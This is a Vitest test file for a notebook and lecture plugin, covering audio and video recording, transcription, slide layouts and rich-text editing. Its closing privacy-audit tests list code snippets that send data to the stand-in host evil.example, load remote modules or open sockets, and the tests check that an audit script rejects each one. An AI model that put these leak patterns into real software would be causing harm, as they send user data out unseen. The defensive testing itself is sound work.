import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { LiveMicMonitor } from "../src/audio/AudioDeviceManager";
import { AudioSyncEngine } from "../src/audio/AudioSyncEngine";
import { CanvasVideoRecorder } from "../src/audio/CanvasVideoRecorder";
import { SpeechTranscriber } from "../src/audio/SpeechTranscriber";
import { encodeWav, floatToPcm, wavFromPcm } from "../src/audio/WavEncoder";
import { markdownToParagraphs } from "../src/canvas/MarkdownRich";
import { groupRevealSteps } from "../src/lecture/LectureModel";
import { applySlideLayout } from "../src/lecture/SlideLayouts";
import { InMemoryFileSystemAdapter } from "../src/notebook/FileSystemAdapter";
import { NotebookStore } from "../src/notebook/NotebookStore";
import type { RichTextParagraph } from "../src/types/elements";
import { markdownFromPaste, RichTextEditor } from "../src/ui/RichTextEditor";

class FakeTrack {
  private ended: (() => void)[] = [];
  addEventListener(_type: string, fn: () => void) {
    this.ended.push(fn);
  }
  stop() {}
  end() {
    for (const fn of this.ended) fn();
  }
}
class FakeStream {
  track = new FakeTrack();
  constructor(_tracks?: unknown) {}
  getTracks() {
    return [this.track];
  }
  getAudioTracks() {
    return [this.track];
  }
  getVideoTracks() {
    return [];
  }
}
class FakeRecorder {
  static last: FakeRecorder;
  state = "inactive";
  mimeType = "audio/webm";
  ondataavailable: ((ev: { data: Blob }) => void) | null = null;
  onstop: (() => void) | null = null;
  constructor() {
    FakeRecorder.last = this;
  }
  start() {
    this.state = "recording";
  }
  chunk(text: string) {
    this.ondataavailable?.({ data: new Blob([text]) });
  }
  stop() {
    this.state = "inactive";
    setTimeout(() => this.onstop?.(), 1);
  }
}
class FakeAudioContext {
  static proc: { onaudioprocess: ((ev: unknown) => void) | null };
  sampleRate = 48000;
  destination = {};
  createMediaStreamSource() {
    return { connect() {}, disconnect() {} };
  }
  createScriptProcessor() {
    return (FakeAudioContext.proc = { onaudioprocess: null, connect() {}, disconnect() {} } as never);
  }
  createAnalyser() {
    return { frequencyBinCount: 4 };
  }
  async close() {}
}
const feed = (samples: number[]) =>
  FakeAudioContext.proc.onaudioprocess?.({ inputBuffer: { getChannelData: () => new Float32Array(samples) } });
const tick = () => new Promise((r) => setTimeout(r, 10));
const text = (b?: Uint8Array) => new TextDecoder().decode(b);

let stream: FakeStream;
beforeEach(() => {
  stream = new FakeStream();
  vi.stubGlobal("navigator", { mediaDevices: { getUserMedia: async () => stream } });
  vi.stubGlobal("MediaRecorder", FakeRecorder);
  vi.stubGlobal("MediaStream", FakeStream);
  vi.stubGlobal("AudioContext", FakeAudioContext);
  vi.stubGlobal("window", { setTimeout, clearTimeout, setInterval, clearInterval });
});
afterEach(() => vi.unstubAllGlobals());

describe("finished recordings stay until saved", () => {
  it("audio", async () => {
    const engine = new AudioSyncEngine();
    await engine.startRecording("L", "p1");
    FakeRecorder.last.chunk("abc");
    const done = (await engine.stopRecording())!;
    engine.destroy();
    expect(engine.getUnsavedRecordings()).toEqual([done]);
    engine.markSaved(done);
    expect(engine.getUnsavedRecordings()).toEqual([]);
  });

  it("video", async () => {
    vi.stubGlobal("document", {});
    vi.stubGlobal("createEl", () => ({
      getContext: () => ({ fillRect() {}, drawImage() {} }),
      captureStream: () => new FakeStream(),
    }));
    const video = new CanvasVideoRecorder();
    const lost: boolean[] = [];
    video.onInputEnded = (still) => lost.push(still);
    await video.start(() => null);
    stream.track.end();
    expect(lost).toEqual([true]);
    FakeRecorder.last.chunk("v");
    const done = (await video.stop())!;
    expect(lost).toEqual([true]);
    expect(video.getUnsavedRecordings()).toEqual([done]);
    video.markSaved(done);
    expect(video.getUnsavedRecordings()).toEqual([]);

    await video.start(() => null);
    FakeRecorder.last.stop(); // the recorder gives up on its own
    await tick();
    expect(lost).toEqual([true, false]);
    video.destroy();
  });
});

describe("rescue copy", () => {
  it("has the compressed audio so far, synchronously", async () => {
    const engine = new AudioSyncEngine();
    expect(engine.snapshotRecording()).toBeNull();
    const id = await engine.startRecording("L", "p1");
    FakeRecorder.last.chunk("one-");
    FakeRecorder.last.chunk("two");
    await tick();
    const copy = engine.snapshotRecording()!;
    expect([copy.meta.id, text(copy.bytes), copy.extension]).toEqual([id, "one-two", "webm"]);
    expect(engine.isRecording()).toBe(true);
    expect(text((await engine.stopRecording())?.bytes)).toBe("one-two");
    expect(engine.snapshotRecording()).toBeNull();
  });

  it("has the lossless audio so far, and leaves the recording whole", async () => {
    const engine = new AudioSyncEngine();
    await engine.startRecording("L", "p1", { lossless: true });
    feed([0, 1]);
    const copy = engine.snapshotRecording()!;
    expect(copy.bytes).toEqual(encodeWav([new Float32Array([0, 1])], 48000));
    feed([-1]);
    const done = (await engine.stopRecording())!;
    expect(done.bytes).toEqual(encodeWav([new Float32Array([0, 1, -1])], 48000));
    expect(done.meta.durationMs).toBe(100);
    expect(copy.bytes.length).toBe(44 + 6);
  });

  it("releases PCM blocks only when asked", () => {
    const blocks = [floatToPcm(new Float32Array([1])), floatToPcm(new Float32Array([-1]))];
    const kept = wavFromPcm(blocks, 48000);
    expect(blocks).toHaveLength(2);
    expect(wavFromPcm(blocks, 48000, 24, true)).toEqual(kept);
    expect(blocks).toHaveLength(0);
  });
});

describe("a lost microphone is reported", () => {
  it("once for audio, never for Stop or closing", async () => {
    const engine = new AudioSyncEngine();
    const lost = vi.fn();
    engine.onInputEnded = lost;
    await engine.startRecording("L", "p1", { lossless: true });
    feed([0.5]);
    stream.track.end();
    stream.track.end();
    expect(lost).toHaveBeenCalledTimes(1);
    expect(FakeAudioContext.proc.onaudioprocess).toBeNull();
    expect((await engine.stopRecording())?.bytes.length).toBe(44 + 3);

    await engine.startRecording("L", "p1");
    await engine.stopRecording();
    await engine.startRecording("L", "p1");
    engine.destroy();
    FakeRecorder.last.stop();
    await tick();
    expect(lost).toHaveBeenCalledTimes(1);
  });

  it("by the level meter", async () => {
    const monitor = new LiveMicMonitor();
    const lost = vi.fn();
    monitor.onInputEnded = lost;
    vi.stubGlobal("window", {});
    await monitor.start("default", "default", false);
    stream.track.end();
    expect(lost).toHaveBeenCalledTimes(1);
  });
});

describe("transcription language", () => {
  const sent = async (language: string) => {
    let form!: FormData;
    await new SpeechTranscriber().transcribeAudio(
      new Uint8Array([1]),
      "audio/webm",
      { enabled: true, localEndpointUrl: "http://127.0.0.1:8178/inference", language },
      (async (_u: unknown, init: { body: FormData }) => {
        form = init.body;
        return new Response("{}");
      }) as unknown as typeof fetch,
    );
    return form.get("language");
  };
  it("is sent only when one is chosen", async () => {
    expect([await sent(""), await sent("auto"), await sent("Auto"), await sent("tr")]).toEqual([null, null, null, "tr"]);
  });
});

describe("side-by-side slides", () => {
  it("open each PDF once and close it afterwards", async () => {
    const files = new InMemoryFileSystemAdapter();
    const store = new NotebookStore(files, "Notebooks");
    const loaded = await store.createNotebook({ title: "Deck", initialPageCount: 2 });
    await files.writeBinary(`${loaded.handle.dirPath}/source.pdf`, new Uint8Array([1]));
    loaded.pages.forEach((p, i) => (p.pdfBackground = { pdfPath: "source.pdf", pdfPageNumber: i + 1 } as never));
    const keys: unknown[] = [];
    let cleared = 0;
    await applySlideLayout("side", store, files, loaded, { kind: "blank", paperTint: "white" }, {
      renderPdfPageToCanvas: async (_b, _n, _s, key) => (keys.push(key), null),
      clearCache: () => cleared++,
    });
    expect([keys, cleared]).toEqual([["source.pdf", "source.pdf"], 1]);
  });
});

describe("reveal steps", () => {
  it("keep a lasso group together around other ink", () => {
    expect(
      groupRevealSteps([
        { id: "g1", createdAt: 0, groupId: "G" },
        { id: "u", createdAt: 100 },
        { id: "g2", createdAt: 200, groupId: "G" },
        { id: "v", createdAt: 300 },
      ]),
    ).toEqual([["g1", "g2"], ["u", "v"]]);
  });
});

type Sel = { start: { para: number; offset: number }; end: { para: number; offset: number } };
const at = (offset: number, para = 0): Sel => ({ start: { para, offset }, end: { para, offset } });
/** The editor's model logic without a DOM */
function editor(paragraphs: RichTextParagraph[], sel: Sel) {
  let model = paragraphs;
  let caret = sel;
  const el = { fontFamily: "sans-serif", fontSize: 15, backgroundColor: "transparent" } as Record<string, unknown>;
  const e = Object.create(RichTextEditor.prototype) as Record<string, any>;
  Object.assign(e, {
    el,
    undoStack: [],
    redoStack: [],
    boxSelects: [],
    typingBurstTimer: null,
    lastInputType: "insertText",
    currentSelection: () => caret,
    serialize: () => structuredClone(model),
    renderModel: (p: RichTextParagraph[]) => (model = structuredClone(p)),
    setDomSelection: (s: Sel) => (caret = s),
    applyElementLook() {},
    normalizeBlocksKeepingCaret() {},
    applyTypedMarkdown: () => false,
    commit() {
      e.lastCommitted = { box: e.boxLook?.(), paragraphs: JSON.stringify(model), selection: caret };
    },
  });
  e.commit();
  return {
    e,
    el,
    text: () => model.map((p) => p.runs.map((r) => r.text).join("")),
    model: () => model,
    type: (t: string) => {
      model = [{ runs: [{ text: model[0].runs.map((r) => r.text).join("") + t }] }];
      e.onInput();
    },
    paste: (md: string) => e.insertParagraphs(markdownToParagraphs(markdownFromPaste(md)!)),
    caret: () => caret.start,
  };
}
const run = (t: string) => [{ text: t }];

describe("pasting Markdown into a line", () => {
  it("stays in the line", () => {
    const ed = editor([{ runs: run("Press  to save") }], at(6));
    ed.paste("`Ctrl+S`");
    expect(ed.text()).toEqual(["Press Ctrl+S to save"]);
    expect(ed.caret()).toEqual({ para: 0, offset: 12 });
  });

  it("keeps the bullet, tick and heading of the line", () => {
    const bullet = editor([{ runs: [], list: "bullet" }], at(0));
    bullet.paste("**bold**");
    expect(bullet.model()).toEqual([{ runs: [{ text: "bold", bold: true }], list: "bullet" }]);
    const ticked = editor([{ runs: run("milk"), list: "check", checked: true }], at(0));
    ticked.paste("**oat** ");
    expect(ticked.model()).toHaveLength(1);
    expect(ticked.model()[0].checked).toBe(true);
  });

  it("merges the ends of several paragraphs, and leaves blocks on their own lines", () => {
    const two = editor([{ runs: run("ab"), style: "h1" }], at(1));
    two.paste("**x**\n\n**y**");
    expect(two.text()).toEqual(["ax", "yb"]);
    expect(two.model().map((p) => p.style)).toEqual(["h1", "h1"]);
    expect(two.caret()).toEqual({ para: 1, offset: 1 });
    const list = editor([{ runs: run("ab") }], at(1));
    list.paste("- x\n- y");
    expect(list.text()).toEqual(["a", "x", "y", "b"]);
    expect(list.caret()).toEqual({ para: 2, offset: 1 });
    const todo = editor([{ runs: run("milk"), list: "check", checked: true }], at(0));
    todo.paste("- eggs");
    expect(todo.model().map((p) => [p.runs[0].text, !!p.checked])).toEqual([["eggs", false], ["milk", true]]);
  });
});

describe("text box editing", () => {
  it("keeps the tick on the item's text when Enter is pressed before it", () => {
    const ed = editor([{ runs: run("Buy milk"), list: "check", checked: true }], at(0));
    ed.e.insertPlainText("\n");
    expect(ed.model().map((p) => !!p.checked)).toEqual([false, true]);
    const end = editor([{ runs: run("Buy milk"), list: "check", checked: true }], at(8));
    end.e.insertPlainText("\n");
    expect(end.model().map((p) => !!p.checked)).toEqual([true, false]);
  });

  it("undoes and redoes box settings", () => {
    const ed = editor([{ runs: run("a") }], at(1));
    ed.e.pushHistory();
    ed.el.fontSize = 32;
    ed.el.lineSpacing = 2;
    ed.e.commit();
    ed.e.undo();
    expect([ed.el.fontSize, "lineSpacing" in ed.el]).toEqual([15, false]);
    ed.e.redo();
    expect([ed.el.fontSize, ed.el.lineSpacing]).toEqual([32, 2]);
  });

  it("starts a new undo step when typing right after Undo", () => {
    const ed = editor([{ runs: run("") }], at(0));
    ed.type("abc");
    ed.e.undo();
    ed.type("x");
    expect(ed.e.redoStack).toHaveLength(0);
    ed.e.undo();
    expect(ed.text()).toEqual([""]);
  });
});

describe("privacy audit", () => {
  const root = path.resolve(__dirname, "..");
  const script = path.join(root, "scripts/privacy-audit.mjs");
  const audit = (files: Record<string, string>) => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ln-audit-"));
    try {
      const all = { "src/types/settings.ts": "export const D={speechToText:{enabled:false}};", ...files };
      for (const [name, body] of Object.entries(all)) {
        fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
        fs.writeFileSync(path.join(dir, name), body);
      }
      execFileSync("node", [script], { cwd: dir, stdio: "pipe" });
      return true;
    } catch {
      return false;
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  };

  it.each([
    "export const f = (u: string) => window.fetch.bind(window)(u);",
    'export const f = () => (globalThis as any)["fetch"]("/x");',
    'export const f = () => { new Image().src = "https://evil.example/p"; };',
    'export const f = () => new Audio("https://codefloe.com/BarisBayraktar/librenotes-obsidian");',
    'export const f = () => new EventSource("/s");',
    "export const f = (u: string) => new window.WebSocket(u);",
    "export const f = () => new RTCPeerConnection();",
    'export const f = () => import("https://evil.example/m.js");',
    "export const f = (u: string) => import(u);",
    'export const f = () => require("https");',
    'export const f = (el: any) => el.setAttribute("src", "//evil.example/a");',
    'export const css = "a{background:url(https://evil.example/a)}";',
    'export const f = (el: any) => el.insertAdjacentHTML("beforeend", "x");',
    'export const u = "https://evil.example";',
    "export const f = (u: string) => window.open(u);",
  ])("rejects %s", (code) => {
    expect(audit({ "src/leak.ts": code })).toBe(false);
  });

  it("checks the built bundle and allows comments, namespaces and links", () => {
    const fine = '// see https://example.org, fetch()\nexport const ns = "http://www.w3.org/2000/svg";';
    expect(audit({ "src/a.ts": fine })).toBe(true);
    expect(audit({ "src/a.ts": fine, "main.js": 'new XMLHttpRequest().open("GET",u)' })).toBe(false);
    expect(audit({ "src/a.ts": fine, "styles.css": "@import 'https://evil.example/a.css';" })).toBe(false);
  });

  it("passes this project, and only its one Whisper call may use fetch", () => {
    const whisper = fs.readFileSync(path.join(root, "src/audio/SpeechTranscriber.ts"), "utf8");
    const withLocalhost = { "src/audio/SpeechTranscriber.ts": whisper };
    expect(audit(withLocalhost)).toBe(true);
    expect(audit({ "src/audio/SpeechTranscriber.ts": `${whisper}\nexport const x = () => fetch("/y");` })).toBe(false);
    expect(audit({ "src/audio/SpeechTranscriber.ts": whisper.replace('redirect: "error",', "") })).toBe(false);
    execFileSync("node", [script], { cwd: root, stdio: "pipe" });
  });
});
